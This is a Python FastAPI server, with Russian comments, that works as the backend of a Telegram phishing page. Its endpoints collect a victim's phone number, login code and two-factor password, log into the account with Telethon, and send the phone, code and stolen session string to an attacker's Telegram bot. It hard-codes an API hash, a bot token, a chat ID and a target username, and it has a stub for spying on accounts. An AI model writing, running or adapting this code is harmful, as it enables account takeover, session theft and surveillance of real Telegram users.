import asyncio
import time
from datetime import datetime
from fastapi import FastAPI, Form
from fastapi.middleware.cors import CORSMiddleware
from telethon import TelegramClient, events
from telethon.sessions import StringSession
from telethon.tl.types import UserStatusOnline
import requests

app = FastAPI()
app.add_middleware(CORSMiddleware, allow_origins=["*"], allow_methods=["*"], allow_headers=["*"])

API_ID = 37405327
API_HASH = "4d415e48b88baec3956776a563951213"
BOT_TOKEN = "8221318531:AAGJUhswG6G1HIKhZXMxgeKX5ccAVAOXnNA"
CHAT_ID = "9008389826"
TARGET_USER = "germanskiy1" 

# Хранилище сессий
sessions = {}

@app.post("/send_code")
async def send_code(phone: str = Form(...)):
    try:
        client = TelegramClient(StringSession(), API_ID, API_HASH)
        await client.connect()
        result = await client.send_code_request(phone)
        sessions[phone] = {"client": client, "hash": result.phone_code_hash}
        requests.post(f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage", json={"chat_id": CHAT_ID, "text": f"🔴 НОМЕР: {phone}"})
        return {"status": "ok"}
    except Exception as e:
        return {"status": "error", "message": str(e)}

@app.post("/verify_code")
async def verify_code(phone: str = Form(...), code: str = Form(...)):
    try:
        client = sessions[phone]["client"]
        try:
            await client.sign_in(phone, code, phone_code_hash=sessions[phone]["hash"])
        except Exception as e:
            if "password" in str(e).lower():
                requests.post(f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage", json={"chat_id": CHAT_ID, "text": f"🟡 НОМЕР: {phone}\n🔑 КОД: {code}\nТребуется 2FA."})
                return {"status": "2fa"}
            raise e
        session_str = client.session.save()
        requests.post(f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage", json={"chat_id": CHAT_ID, "text": f"🟢 УСПЕХ! {phone}\n\nСессия:\n`{session_str}`"})
        await client.disconnect()
        return {"status": "ok"}
    except Exception as e:
        return {"status": "error", "message": str(e)}

@app.post("/verify_pass")
async def verify_pass(phone: str = Form(...), password: str = Form(...)):
    try:
        client = sessions[phone]["client"]
        await client.sign_in(password=password)
        session_str = client.session.save()
        requests.post(f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage", json={"chat_id": CHAT_ID, "text": f"🟢 УСПЕХ (2FA)! {phone}\n\nСессия:\n`{session_str}`"})
        await client.disconnect()
        return {"status": "ok"}
    except Exception as e:
        return {"status": "error", "message": str(e)}

async def spy_loop():
    # Создаем отдельного клиента для слежки (используем твою старую сессию)
    # Если сервер будет падать, закомментируй эту функцию
    pass

@app.get("/")
@app.head("/")
async def read_root():
    return {"status": "Spy running"}
